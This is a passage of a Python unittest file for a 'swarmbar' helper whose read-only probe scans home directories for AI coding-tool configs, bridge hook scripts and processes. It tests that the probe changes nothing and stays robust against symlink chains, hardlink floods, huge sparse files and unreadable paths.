            self.assertIsNone(helper.peer_agent(None))

    def test_process_start_of_this_process_is_stable(self):
        first = helper.process_start(os.getpid())
        self.assertIsInstance(first, str)
        self.assertTrue(first)
        self.assertEqual(helper.process_start(os.getpid()), first)
        self.assertIsNone(helper.process_start(0))

    def test_process_started_at_of_this_process_is_recent(self):
        started = helper.process_started_at(os.getpid())
        self.assertIsInstance(started, float)
        self.assertLessEqual(started, time.time() + 1)
        self.assertGreater(started, time.time() - 86400)
        self.assertIsNone(helper.process_started_at(0))

    def test_process_started_at_counts_linux_ticks_after_boot(self):
        with mock.patch.object(helper, "process_start", return_value="250"), \
                mock.patch.object(helper, "boot_time", return_value=1000), \
                mock.patch("os.sysconf", return_value=100):
            self.assertEqual(helper.process_started_at(5), 1002.5)
        with mock.patch.object(helper, "process_start", return_value="250"), \
                mock.patch.object(helper, "boot_time", return_value=None):
            self.assertIsNone(helper.process_started_at(5))

    def test_process_started_at_reads_darwin_lstart(self):
        text = "Tue Dec 8 10:00:00 2026"
        with mock.patch.object(helper, "process_start", return_value=text):
            self.assertEqual(helper.process_started_at(5),
                             time.mktime(time.strptime(text, "%a %b %d %H:%M:%S %Y")))
        with mock.patch.object(helper, "process_start", return_value="not a time"):
            self.assertIsNone(helper.process_started_at(5))

    def test_boot_time_reads_btime(self):
        stat_text = b"cpu  1 2 3\nintr 1 2 3\nbtime 1700000000\nprocesses 5\n"
        with mock.patch("builtins.open", mock.mock_open(read_data=stat_text)):
            self.assertEqual(helper.boot_time(), 1700000000)
        with mock.patch("builtins.open", side_effect=OSError("no /proc")):
            self.assertIsNone(helper.boot_time())

    def test_peer_uid_of_a_socketpair_is_ours(self):
        left, right = socket.socketpair(socket.AF_UNIX, socket.SOCK_STREAM)
        try:
            self.assertEqual(helper.peer_uid(left), os.getuid())
        finally:
            left.close()
            right.close()

    def test_peer_chain_is_bounded_and_fails_empty(self):
        rows = "".join("%5d %5d 1000 u ? sh sh\n" % (pid, pid + 1) for pid in range(100, 130))
        for _ in self.on_each(rows, 100):
            self.assertEqual(len(helper.peer_chain(None)), helper.PEER_DEPTH)
        for system, _ in self.on_each(rows, 100, code=1):
            if system == "Darwin":
                self.assertEqual(helper.peer_chain(None), [])
        with mock.patch.object(helper, "peer_pid", return_value=None):
            self.assertEqual(helper.peer_chain(None), [])


FAKE_PS = """#!/bin/sh
# Stands in for ps in the probe's own process: one synthetic claude. Linux's
# is asked for its state as well.
case "$*" in
  *-axo*stat=*) echo "  4242     1 $(id -u) $(id -u) someone  ttys001  S  claude" ;;
  *-axo*) echo "  4242     1 $(id -u) $(id -u) someone  ttys001  claude" ;;
  *args=*) echo " 4242 claude --resume s1" ;;
  *ruid=*) echo " 4242 $(id -u)" ;;
esac
"""

FAKE_FAIL = """#!/bin/sh
exit 1
"""


def tree_state(root):
    """Every path under root with its size, mode and mtime, links unfollowed.
    The probe passes only if this is identical before and after it runs."""
    state = {}
    for directory, names, files in os.walk(root):
        for name in sorted(names + files):
            path = os.path.join(directory, name)
            info = os.lstat(path)
            state[os.path.relpath(path, root)] = (info.st_size, info.st_mode, info.st_mtime_ns)
    return state


class ProbeTests(unittest.TestCase):
    """`python3 - probe` reports and never changes anything on the host."""

    def setUp(self):
        stop_the_clock(self)
        self.root = tempfile.mkdtemp(prefix="swarmbar-probe-test-")
        self.addCleanup(shutil.rmtree, self.root, True)
        self.home = os.path.join(self.root, "home", "u")
        os.makedirs(self.home)
        self.env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home})
        self.env.start()
        self.addCleanup(self.env.stop)

    def put(self, relative, text, mode=0o644):
        path = os.path.join(self.home, relative)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as handle:
            handle.write(text)
        os.chmod(path, mode)
        return path

    def probe(self, runner=None):
        with mock.patch.object(helper, "run_command", runner or FakeRunner(ps="")):
            return helper.probe()

    def populate(self):
        """A home with every kind of thing the probe looks at, including the
        bridge files that make main() set up a hook socket."""
        self.put(".claude/projects/-home-u-work/s1.jsonl", '{"type":"user"}\n')
        self.put(".claude/settings.json", '{"hooks": {"Stop": "swarmbar-remote-hook.sh"}}\n')
        self.put(".kimi-code/config.toml", "[providers]\n")
        self.put(".codex/sessions/2026/01/01/rollout-a.jsonl", "{}\n")
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n", 0o700)
        self.put(".swarmbar/swarmbar-helper", "# helper\n", 0o700)
        self.put(".config/opencode/plugins/swarmbar-remote.js", "// plugin\n")

    def test_a_link_chain_in_one_home_never_fails_the_probe(self):
        # find_01ES21Y9YSjydbG9EEvfFsNf: os.path.realpath raised
        # RecursionError on a long chain of links, which the probe's reads,
        # expecting OSError, let through to fail every home's view.
        self.populate()
        other = os.path.join(self.root, "home", "v")
        links = os.path.join(other, ".chain")
        os.makedirs(os.path.join(links, "l1500"))
        for n in range(1500):
            os.symlink("l%d" % (n + 1), os.path.join(links, "l%d" % n))
        heads = (".kimi-code/config.toml", ".config/opencode/opencode.json",
                 ".swarmbar/swarmbar-remote-hook.sh", ".codex", ".claude-x")
        for relative in heads:
            head = os.path.join(other, relative)
            os.makedirs(os.path.dirname(head), exist_ok=True)
            os.symlink(os.path.join(links, "l0"), head)
        real_isdir = os.path.isdir
        # Python 3.13 and later follow the chain to its end in a loop, so
        # the RecursionError older ones raise is raised on every version.
        with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home + ":" + other}), \
                mock.patch.object(helper, "cross_user", return_value=os.geteuid()), \
                mock.patch.object(helper.os.path, "isdir",
                                  lambda p: True if ".claude-x" in p else real_isdir(p)), \
                mock.patch.object(helper.os.path, "realpath",
                                  too_deep_under(*[os.path.join(other, head) for head in heads])):
            result = self.probe()
        self.assertTrue(result["ok"], result)
        mine = dict((c["tool"], c) for c in result["configs"][self.home])
        self.assertTrue(mine["claude"]["sha256"])
        self.assertTrue(mine["kimi"]["sha256"])
        self.assertIn(other, [home["path"] for home in result["homes"]])
        # Could not resolve is listed as could not read, never as absent.
        theirs = [c for c in result["configs"][other] if c["tool"] == "kimi"]
        self.assertEqual([c["sha256"] for c in theirs], [None])

    def test_one_home_has_only_a_share_of_the_probe(self):
        # find_01VLYsPExUrMqVScn8agsUMG: every .claude* profile in a home
        # was listed, and each one's settings and backup text returned,
        # with no limit on how many or how much. Hardlinked into thousands
        # of profiles, one maximum-size file made the root probe's reply
        # bigger than the Mac reads, and setup failed for every user.
        other = os.path.join(self.root, "home", "v")
        os.makedirs(other)
        big = os.path.join(other, "big.json")
        with open(big, "w") as handle:
            handle.write('{"a": "' + "x" * (helper.CONFIG_TEXT_MAX - 16) + '"}')
        for n in range(2000):
            profile = os.path.join(other, ".claude-%04d" % n)
            os.makedirs(os.path.join(profile, "projects"))
            os.link(big, os.path.join(profile, "settings.json"))
            os.link(big, os.path.join(profile, "settings.json" + helper.BACKUP_SUFFIX))
        for n in range(100):
            self.put(".claude/w%d" % n, "")
        self.put(".claude/projects/-home-u-work/s1.jsonl", '{"type":"user"}\n')
        self.put(".claude/settings.json", '{"hooks": {}}\n')
        started = time.perf_counter()
        with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": other + ":" + self.home}):
            result = self.probe()
        self.assertLess(time.perf_counter() - started, 20)
        self.assertTrue(result["ok"], result)
        self.assertLess(len(json.dumps(result)), helper.PROBE_TEXT_TOTAL + 1024 * 1024)
        self.assertLessEqual(len(result["configs"][other]), helper.MAX_PROBE_PROFILES_PER_HOME)
        self.assertLessEqual(len(result["claude_dirs"][other]), helper.MAX_PROBE_PROFILES_PER_HOME)
        # Partly looked at, never nothing there: the profiles past the
        # share are named in a warning, and those listed keep their hash.
        self.assertTrue(result["configs"][other])
        self.assertTrue(all(c["sha256"] for c in result["configs"][other]))
        self.assertTrue([w for w in result["warnings"] if other in w and "partly" in w])
        self.assertLessEqual(len(result["warnings"]), helper.MAX_WARNINGS)
        # Every other home's entries are intact.
        mine = [c for c in result["configs"][self.home] if c["tool"] == "claude"]
        self.assertEqual([c["text"] for c in mine], ['{"hooks": {}}\n'])
        self.assertTrue(mine[0]["sha256"])

    def test_claude_is_not_said_to_be_set_up_with_profiles_left_to_look_at(self):
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n")
        for n in range(helper.MAX_PROBE_PROFILES_PER_HOME):
            self.put(".claude-%02d/settings.json" % n, '"swarmbar-remote-hook.sh"\n')
            os.makedirs(os.path.join(self.home, ".claude-%02d" % n, "projects"))
        self.assertEqual(self.probe()["installed"][self.home], ["claude"])
        os.makedirs(os.path.join(self.home, ".claude-more", "projects"))
        result = self.probe()
        self.assertEqual((result["installed"][self.home], result["installed_unknown"][self.home]), ([], ["claude"]))
        # One that is known to lack its hooks decides it.
        self.put(".claude-00/settings.json", "{}\n")
        result = self.probe()
        self.assertEqual((result["installed"][self.home], result["installed_unknown"][self.home]), ([], []))

    def test_huge_files_in_one_home_never_fail_the_probe(self):
        # A user's 1 TiB sparse helper copy and config. Read whole, either
        # would fail the root probe for every home on the host.
        self.populate()
        other = os.path.join(self.root, "home", "v")
        os.makedirs(os.path.join(other, ".kimi-code"))
        with open(os.path.join(other, ".kimi-code", "config.toml"), "w") as handle:
            handle.write("[providers]\n")
        for relative in (".swarmbar/swarmbar-helper", ".kimi-code/config.toml"):
            with open(os.path.join(self.home, relative), "r+b") as handle:
                handle.truncate(1 << 40)
        started = time.perf_counter()
        with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home + ":" + other}):
            result = self.probe()
        self.assertLess(time.perf_counter() - started, 15)
        self.assertTrue(result["ok"])
        mine = os.path.join(self.home, ".swarmbar", "swarmbar-helper")
        self.assertIn({"path": mine, "sha256": None}, result["helper"])
        config = [c for c in result["configs"][self.home] if c["tool"] == "kimi"][0]
        self.assertIsNone(config["sha256"])
        intact = [c for c in result["configs"][other] if c["tool"] == "kimi"][0]
        self.assertEqual(intact["sha256"], hashlib.sha256(b"[providers]\n").hexdigest())

    def test_another_users_helper_link_is_never_read(self):
        # Linked to a file that never ends, as /proc/kmsg is.
        os.makedirs(os.path.join(self.home, ".swarmbar"))
        endless = os.path.join(self.root, "endless")
        os.mkfifo(endless)
        mine = os.path.join(self.home, ".swarmbar", "swarmbar-helper")
        os.symlink(endless, mine)
        result = []
        with mock.patch.object(helper, "cross_user", return_value=os.geteuid()):
            reader = threading.Thread(target=lambda: result.append(
                helper.home_helper(look_at(self, self.home))))
            reader.daemon = True
            reader.start()
            reader.join(5)
        self.assertFalse(reader.is_alive(), "blocked reading a helper link")
        self.assertIn({"path": mine, "sha256": None}, result[0])

    def test_probe_writes_nothing(self):
        self.populate()
        bin_dir = os.path.join(self.root, "bin")
        os.makedirs(bin_dir)
        for name, text in (("ps", FAKE_PS), ("sudo", FAKE_FAIL), ("tmux", FAKE_FAIL),
                           ("lsof", FAKE_FAIL)):
            path = os.path.join(bin_dir, name)
            with open(path, "w") as handle:
                handle.write(text)
            os.chmod(path, 0o755)
        script = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
        with open(script, "rb") as handle:
            source = handle.read()
        env = dict(os.environ, SWARMBAR_HELPER_HOMES=self.home, HOME=self.home,
                   PATH=bin_dir + os.pathsep + os.environ.get("PATH", ""))
        before = tree_state(self.root)
        # The Mac's exact argv. -B matters: Apple's python 3.9 otherwise
        # caches its startup modules' bytecode under ~/Library/Caches before
        # the first line of the helper runs.
        done = subprocess.run([sys.executable, "-B", "-", "probe"], input=source, env=env,
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30)
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(done.stderr, b"")
        after = tree_state(self.root)
        self.assertEqual(sorted(set(after) ^ set(before)), [])
        self.assertEqual(after, before)
        lines = done.stdout.decode().splitlines()
        self.assertEqual(len(lines), 1)
        result = json.loads(lines[0])
        self.assertTrue(result["ok"])
        self.assertFalse(result["sudo_ok"])
        self.assertEqual([p["comm"] for p in result["processes"]], ["claude"])
        self.assertNotIn("screen", result["processes"][0])
        self.assertIn("claude", result["installed"][self.home])

    def test_probe_reports_configs_with_hash(self):
        text = '{"hooks": {}}\n'
        path = self.put(".claude/settings.json", text)
        big = self.put(".config/opencode/opencode.json", "x" * (256 * 1024 + 1))
        self.put(".bearcode/config.toml", "[hooks]\n")
        configs = self.probe()["configs"][self.home]
        by_path = dict((c["path"], c) for c in configs)
        claude = by_path[os.path.realpath(path)]
        self.assertEqual(claude["tool"], "claude")
        self.assertEqual(claude["sha256"], hashlib.sha256(text.encode()).hexdigest())
        self.assertEqual(claude["text"], text)
        oversized = by_path[os.path.realpath(big)]
        self.assertEqual(oversized["tool"], "opencode")
        self.assertIsNone(oversized["text"])
        with open(big, "rb") as handle:
            self.assertEqual(oversized["sha256"], hashlib.sha256(handle.read()).hexdigest())
        self.assertEqual(by_path[os.path.realpath(
            os.path.join(self.home, ".bearcode/config.toml"))]["tool"], "bearcode")
        # Bridge scripts are allowlisted for writing but are not configs.
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n")
        tools = [c["tool"] for c in self.probe()["configs"][self.home]]
        self.assertEqual(sorted(tools), ["bearcode", "claude", "opencode"])

    def test_probe_reports_a_configs_backup(self):
        # Undo restores the backup's own bytes when they mean what it made,
        # so the probe carries them, read as carefully as the config.
        original = '{\n  "theme": "light"\n}\n'
        path = self.put(".claude/settings.json", '{"hooks": {}}\n')
        self.put(".claude/settings.json.backup-swarmbar", original)
        self.put(".bearcode/config.toml", "[hooks]\n")
        by_path = dict((c["path"], c) for c in self.probe()["configs"][self.home])
        self.assertEqual(by_path[os.path.realpath(path)]["backup_text"], original)
        self.assertNotIn("backup_unreadable", by_path[os.path.realpath(path)])
        without = by_path[os.path.realpath(os.path.join(self.home, ".bearcode/config.toml"))]
        self.assertIsNone(without["backup_text"])
        self.assertNotIn("backup_unreadable", without)

    def test_probe_tells_an_unreadable_backup_from_none(self):
        # Null text alone read as a config that never had a backup, and the
        # Mac said nothing where it could not look.
        backup = os.path.join(self.home, ".config/opencode/opencode.json" + helper.BACKUP_SUFFIX)
        self.put(".config/opencode/opencode.json", "{}\n")

        def reported():
            entry = self.probe()["configs"][self.home][0]
            return entry["text"], entry["backup_text"], entry.get("backup_unreadable")

        self.assertEqual(reported(), ("{}\n", None, None))
        with open(backup, "wb") as handle:
            handle.write(b"\xff")
        self.assertEqual(reported(), ("{}\n", None, True))
        with open(backup, "w") as handle:
            handle.write("x" * (helper.CONFIG_TEXT_MAX + 1))
        self.assertEqual(reported(), ("{}\n", None, True))
        os.unlink(backup)
        os.symlink("opencode.json", backup)
        self.assertEqual(reported(), ("{}\n", None, True))
        # Read, and then left out of the reply for its size.
        os.unlink(backup)
        self.put(".config/opencode/opencode.json" + helper.BACKUP_SUFFIX, "{}\n")
        with mock.patch.object(helper, "PROBE_TEXT_PER_HOME", 4):
            self.assertEqual(reported(), (None, None, True))
        self.assertEqual(reported(), ("{}\n", "{}\n", None))

    def test_each_file_is_read_once_whatever_is_asked_about_it(self):
        # Whether a profile has its hooks, what its settings say and whether
        # it has any were three questions that each read the file whole, up
        # to 16 MB of it, and any number of accounts can have 32 profiles.
        self.populate()
        os.makedirs(os.path.join(self.home, ".claude-work", "projects"))
        os.symlink(os.path.join(self.home, ".claude", "settings.json"),
                   os.path.join(self.home, ".claude-work", "settings.json"))
        self.put(".bearcode/config.toml", 'command = "swarmbar-remote-kimi-hook.sh"\n')
        self.put(".config/opencode/opencode.json", '{"plugin": ["swarmbar-remote.js"]}\n')
        self.put(".config/opencode/opencode.jsonc", "{}\n")
        self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n")
        configs = (".claude/settings.json",) + helper.ALLOWED[1:5]
        for relative in configs:
            self.put(relative + helper.BACKUP_SUFFIX, "{}\n")
        files = dict((os.stat(os.path.join(self.home, relative)).st_ino, relative)
                     for relative in configs + tuple(relative + helper.BACKUP_SUFFIX for relative in configs)
                     + helper.BRIDGE_PATHS + (helper.USER_HELPER,))
        read, real = collections.Counter(), helper.bounded_digest

        def reading(handle, *rest):
            read[files.get(os.fstat(handle.fileno()).st_ino)] += 1
            return real(handle, *rest)
        with mock.patch.object(helper, "bounded_digest", reading):
            result = self.probe()
        # Beside them the helper that is running, which is no home's.
        self.assertEqual(read, dict((relative, 1) for relative in list(files.values()) + [None]))
        self.assertEqual(result["installed"][self.home], ["claude", "bearcode", "opencode"])
        self.assertEqual(len([c for c in result["configs"][self.home] if c["backup_text"]]), len(configs))

    def test_a_mark_is_found_wherever_it_lies(self):
        # A config is gone through in blocks, and the end of one may be
        # where the name of the bridge is.
        self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n")
        mark = helper.BRIDGE_MARK.decode()
        with mock.patch.object(helper, "PROBE_READ_BLOCK", 64):
            for before in list(range(40, 70)) + [0, 191, 1000]:
                self.put(".kimi-code/config.toml", "x" * before + mark + "y" * 90)
                self.assertEqual(self.probe()["installed"][self.home], ["kimi"], before)
            self.put(".kimi-code/config.toml", "x" * 64 + mark[:-1] + "x" * 60 + mark[1:])
            self.assertEqual(self.probe()["installed"][self.home], [])

    def test_probe_skips_backup_claude_roots(self):
        self.put(".claude/settings.json", "{}\n")
        self.put(".claude-cio.pre-symlink-backup/settings.json", "{}\n")
        self.put(".claude-cio.pre-symlink-backup/projects/p/s.jsonl", "{}\n")
        paths = [c["path"] for c in self.probe()["configs"][self.home]]
        self.assertEqual(paths, [os.path.realpath(os.path.join(self.home, ".claude/settings.json"))])

    def test_probe_dedupes_claude_settings_by_realpath(self):
        shared = self.put(".claude/settings.json", "{}\n")
        os.makedirs(os.path.join(self.home, ".claude-work"))
        os.symlink(shared, os.path.join(self.home, ".claude-work", "settings.json"))
        configs = self.probe()["configs"][self.home]
        self.assertEqual([c["path"] for c in configs], [os.path.realpath(shared)])

    def test_probe_reports_bridge_files_with_hash(self):
        script = self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n", 0o700)
        bridges = self.probe()["bridges"][self.home]
        by_path = dict((b["path"], b) for b in bridges)
        self.assertEqual(sorted(by_path), sorted(os.path.join(self.home, p) for p in (
            ".swarmbar/swarmbar-remote-hook.sh", ".swarmbar/swarmbar-remote-kimi-hook.sh",
            ".config/opencode/plugins/swarmbar-remote.js")))
        self.assertEqual(by_path[script]["sha256"], hashlib.sha256(b"#!/bin/sh\n").hexdigest())
        self.assertNotIn("unreadable", by_path[script])
        # Absent is a null hash, never "unreadable".
        absent = by_path[os.path.join(self.home, ".swarmbar/swarmbar-remote-kimi-hook.sh")]
        self.assertIsNone(absent["sha256"])
        self.assertNotIn("unreadable", absent)

    def test_probe_reports_unreadable_bridge_files(self):
        path = self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n", 0o700)
        real_open = open

        def refusing(name, *args, **kwargs):
            if os.path.realpath(name) == os.path.realpath(path):
                raise PermissionError(13, "Permission denied")
            return real_open(name, *args, **kwargs)
        with mock.patch("builtins.open", side_effect=refusing):
            result = self.probe()
        entry = [b for b in result["bridges"][self.home] if b["path"] == path][0]
        self.assertIsNone(entry["sha256"])
        self.assertTrue(entry["unreadable"])
        self.assertTrue(any(path in w for w in result["warnings"]), result["warnings"])

    def test_probe_refuses_bridge_files_not_the_owners_own(self):
        path = self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n", 0o700)
        os.chmod(os.path.dirname(path), 0o777)
        self.addCleanup(os.chmod, os.path.dirname(path), 0o700)
        entry = [b for b in self.probe()["bridges"][self.home] if b["path"] == path][0]
        self.assertIsNone(entry["sha256"])
        self.assertTrue(entry["unreadable"])

    def test_probe_reports_used_claude_dirs(self):
        self.put(".claude/projects/p/s.jsonl", "{}\n")
        self.put(".claude/settings.json", "{}\n")
        self.put(".claude-work/projects/p/s.jsonl", "{}\n")
        # Not used: no projects. A backup by name, and a link to a used dir.
        self.put(".claude-empty/settings.json", "{}\n")
        self.put(".claude-old.bak/projects/p/s.jsonl", "{}\n")
        os.symlink(os.path.join(self.home, ".claude"), os.path.join(self.home, ".claude-link"))
        dirs = self.probe()["claude_dirs"][self.home]
        real = os.path.realpath(self.home)
        self.assertEqual(dirs, [
            {"path": os.path.join(real, ".claude"), "settings": "present"},
            {"path": os.path.join(real, ".claude-work"), "settings": "missing"},
        ])

    def test_probe_reports_each_homes_realpath(self):
        # Every file path it reports is a realpath, so the Mac needs the
        # home's own to tell which home a path is in.
        self.assertEqual(self.probe()["real_homes"], {self.home: os.path.realpath(self.home)})

    def test_probe_reports_unreadable_claude_settings(self):
        self.put(".claude/projects/p/s.jsonl", "{}\n")
        path = self.put(".claude/settings.json", "{}\n")
        real_open = open

        def refusing(name, *args, **kwargs):
            if os.path.realpath(name) == os.path.realpath(path):
                raise PermissionError(13, "Permission denied")
            return real_open(name, *args, **kwargs)
        with mock.patch("builtins.open", side_effect=refusing):
            dirs = self.probe()["claude_dirs"][self.home]
        self.assertEqual([d["settings"] for d in dirs], ["unreadable"])

    def test_probe_reports_config_identity_for_hardlinks(self):
        # Two profiles sharing one settings.json by hardlink have two
        # realpaths but one file. dev and ino let the Mac plan one write for
        # it, where a second write would find the hash already changed.
        shared = self.put(".claude/settings.json", "{}\n")
        os.makedirs(os.path.join(self.home, ".claude-work"))
        linked = os.path.join(self.home, ".claude-work", "settings.json")
        os.link(shared, linked)
        configs = self.probe()["configs"][self.home]
        self.assertEqual(len(configs), 2)
        info = os.stat(shared)
        for config in configs:
            self.assertEqual((config["dev"], config["ino"]), (info.st_dev, info.st_ino))

    def test_probe_reports_tools_present(self):
        self.put(".claude/projects/p/s.jsonl", "{}\n")
        self.put(".claude-old/projects/p/s.jsonl", "{}\n")
        self.put(".grok/active_sessions.json", "{}\n")
        self.put(".gemini/antigravity-cli/history.jsonl", "")
        self.put(".local/share/opencode/opencode.db", "")
        # A config dir with no projects is not Claude in use.
        self.put(".claude-empty/settings.json", "{}\n")
        tools = self.probe()["tools"][self.home]
        self.assertEqual(tools, ["claude", "opencode", "grok", "antigravity"])

    def test_probe_detects_installed_bridges(self):
        self.put(".claude/projects/p/s.jsonl", "{}\n")
        self.put(".claude/settings.json", '{"command": "~/.swarmbar/swarmbar-remote-hook.sh"}\n')
        self.put(".kimi-code/config.toml", 'command = "swarmbar-hook.sh"\n')
        self.put(".bearcode/config.toml", 'command = "swarmbar-remote-kimi-hook.sh"\n')
        self.put(".config/opencode/opencode.jsonc", '{"plugin": ["swarmbar-remote.js"]}\n')
        # Each bridge counts only once its script is there too.
        self.assertEqual(self.probe()["installed"][self.home], [])
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n")
        self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n")
        self.put(".config/opencode/plugins/swarmbar-remote.js", "// plugin\n")
        self.assertEqual(self.probe()["installed"][self.home], ["claude", "bearcode", "opencode"])

    def test_claude_counts_as_installed_only_in_every_root(self):
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n")
        self.put(".claude/projects/p/s.jsonl", "{}\n")
        self.put(".claude/settings.json", '"swarmbar-remote-hook.sh"\n')
        self.put(".claude-work/projects/p/s.jsonl", "{}\n")
        self.assertEqual(self.probe()["installed"][self.home], [])
        self.put(".claude-work/settings.json", '"swarmbar-remote-hook.sh"\n')
        self.assertEqual(self.probe()["installed"][self.home], ["claude"])

    def test_probe_sudo_ok_comes_from_sudo_n_true(self):
        class Sudo(FakeRunner):
            def __call__(self, argv, timeout=5, **options):
                if argv[0] == "sudo":
                    self.calls.append((list(argv), timeout))
                    return completed(argv, 0, "")
                return FakeRunner.__call__(self, argv, timeout, **options)
        runner = Sudo(ps="")
        self.assertTrue(self.probe(runner)["sudo_ok"])
        self.assertIn((["sudo", "-n", "true"], 5), runner.calls)
        self.assertFalse(self.probe(FakeRunner(ps=""))["sudo_ok"])
        with mock.patch.object(helper, "run_command",
                               side_effect=subprocess.TimeoutExpired("sudo", 5)):
            self.assertFalse(helper.probe()["sudo_ok"])

    def test_probe_never_captures_panes(self):
        runner = FakeRunner(ps="  700  1 1000 u pts/2 agy agy\n",
                            panes={"/tmp/tmux-1000/default": "%3 1\n"})
        with mock.patch.object(helper, "tmux_sockets",
                               return_value=[("/tmp/tmux-1000/default", 1000)]), \
                mock.patch.object(helper, "tmux_identity", return_value={}), \
                mock.patch.object(helper, "real_uids", return_value={}), \
                mock.patch.object(helper, "process_cwd", return_value="/work"):
            result = self.probe(runner)
        self.assertFalse(any("capture-pane" in call for call in runner.calls))
        self.assertEqual(result["processes"][0]["pane"],
                         {"socket": "/tmp/tmux-1000/default", "id": "%3"})
        self.assertNotIn("screen", result["processes"][0])
        self.assertFalse(result["processes_failed"])

    def test_probe_reports_failed_ps(self):
        result = self.probe(FakeRunner(ps_code=1))
        self.assertTrue(result["processes_failed"])
        self.assertEqual(result["processes"], [])

    def test_probe_hashes_installed_helpers(self):
        self.put(".swarmbar/swarmbar-helper", "# helper\n", 0o700)
        result = self.probe()
        mine = os.path.join(self.home, ".swarmbar", "swarmbar-helper")
        self.assertIn({"path": mine, "sha256": hashlib.sha256(b"# helper\n").hexdigest()},
                      result["helper"])

    def test_probe_identity_fields(self):
        result = self.probe()
        self.assertEqual(result["protocol"], helper.PROTOCOL_VERSION)
        self.assertEqual(result["euid"], os.geteuid())
        for key in ("system", "python", "hostname", "user"):
            self.assertIsInstance(result[key], str)
        self.assertEqual(result["homes"], [{"path": self.home, "user": helper.home_owner(self.home)[0]}])

    def test_unreadable_config_is_reported_not_dropped(self):
        path = self.put(".kimi-code/config.toml", "[hooks]\n")
        real_open = open

        def refusing(name, *args, **kwargs):
            if os.path.realpath(name) == os.path.realpath(path):
                raise PermissionError(13, "Permission denied")
            return real_open(name, *args, **kwargs)
        with mock.patch("builtins.open", side_effect=refusing):
            result = self.probe()
        info = os.stat(path)
        self.assertEqual(result["configs"][self.home], [
            {"tool": "kimi", "path": os.path.realpath(path), "sha256": None, "text": None,
             "dev": info.st_dev, "ino": info.st_ino}])
        self.assertTrue(any("kimi" in w and path in w for w in result["warnings"]), result["warnings"])

    def test_unreadable_bridge_config_is_unknown_not_missing(self):
        self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n")
        path = self.put(".kimi-code/config.toml", 'command = "swarmbar-remote-kimi-hook.sh"\n')
        real_open = open

        def refusing(name, *args, **kwargs):
            if os.path.realpath(name) == os.path.realpath(path):
                raise PermissionError(13, "Permission denied")
            return real_open(name, *args, **kwargs)
        with mock.patch("builtins.open", side_effect=refusing):
            result = self.probe()
        self.assertEqual(result["installed"][self.home], [])
        self.assertEqual(result["installed_unknown"][self.home], ["kimi"])
        self.assertTrue(any("kimi" in w for w in result["warnings"]), result["warnings"])
        # Readable again, it is simply installed, and nothing is unknown.
        result = self.probe()
        self.assertEqual(result["installed"][self.home], ["kimi"])
        self.assertEqual(result["installed_unknown"][self.home], [])

    def refusing_open(self, *paths):
        """open() that refuses these files, the way a mode 600 file of
        another user refuses."""
        real_open = open
        refused = set(os.path.realpath(p) for p in paths)

        def refusing(name, *args, **kwargs):
            if isinstance(name, str) and os.path.realpath(name) in refused:
                raise PermissionError(13, "Permission denied")
            return real_open(name, *args, **kwargs)
        return mock.patch("builtins.open", side_effect=refusing)

    def test_unreadable_opencode_config_is_unknown_not_missing(self):
        # No opencode.json at all, and an .jsonc that cannot be read: that
        # is could-not-tell, never not-set-up.
        self.put(".config/opencode/plugins/swarmbar-remote.js", "// plugin\n")
        jsonc = self.put(".config/opencode/opencode.jsonc", '{"plugin": ["swarmbar-remote"]}\n')
        with self.refusing_open(jsonc):
            result = self.probe()
        self.assertEqual(result["installed"][self.home], [])
        self.assertEqual(result["installed_unknown"][self.home], ["opencode"])
        self.assertTrue(any("opencode" in w for w in result["warnings"]), result["warnings"])

        # One that does not name the plugin beside one that cannot be read
        # still cannot say.
        self.put(".config/opencode/opencode.json", "{}\n")
        with self.refusing_open(jsonc):
            result = self.probe()
        self.assertEqual(result["installed_unknown"][self.home], ["opencode"])

        # Readable, it is simply installed; and with neither naming it, not.
        self.assertEqual(self.probe()["installed"][self.home], ["opencode"])
        self.put(".config/opencode/opencode.jsonc", "{}\n")
        result = self.probe()
        self.assertEqual((result["installed"][self.home], result["installed_unknown"][self.home]), ([], []))

    @unittest.skipIf(os.geteuid() == 0, "root traverses any directory")
    def test_config_in_an_untraversable_dir_is_unreadable_not_absent(self):
        self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n", 0o700)
        path = os.path.realpath(
            self.put(".kimi-code/config.toml", 'command = "swarmbar-remote-kimi-hook.sh"\n'))
        locked = os.path.join(self.home, ".kimi-code")
        os.chmod(locked, 0)
        self.addCleanup(os.chmod, locked, 0o755)
        result = self.probe()
        entries = [c for c in result["configs"][self.home] if c["tool"] == "kimi"]
        self.assertEqual([(c["path"], c["sha256"], c["text"]) for c in entries], [(path, None, None)])
        self.assertTrue(any("kimi" in w and path in w for w in result["warnings"]), result["warnings"])
        self.assertEqual(result["installed"][self.home], [])
        self.assertEqual(result["installed_unknown"][self.home], ["kimi"])

    @unittest.skipIf(os.geteuid() == 0, "root traverses any directory")
    def test_bridge_in_an_untraversable_dir_is_unknown_not_missing(self):
        self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n", 0o700)
        self.put(".kimi-code/config.toml", 'command = "swarmbar-remote-kimi-hook.sh"\n')
        locked = os.path.join(self.home, ".swarmbar")
        os.chmod(locked, 0)
        self.addCleanup(os.chmod, locked, 0o700)
        result = self.probe()
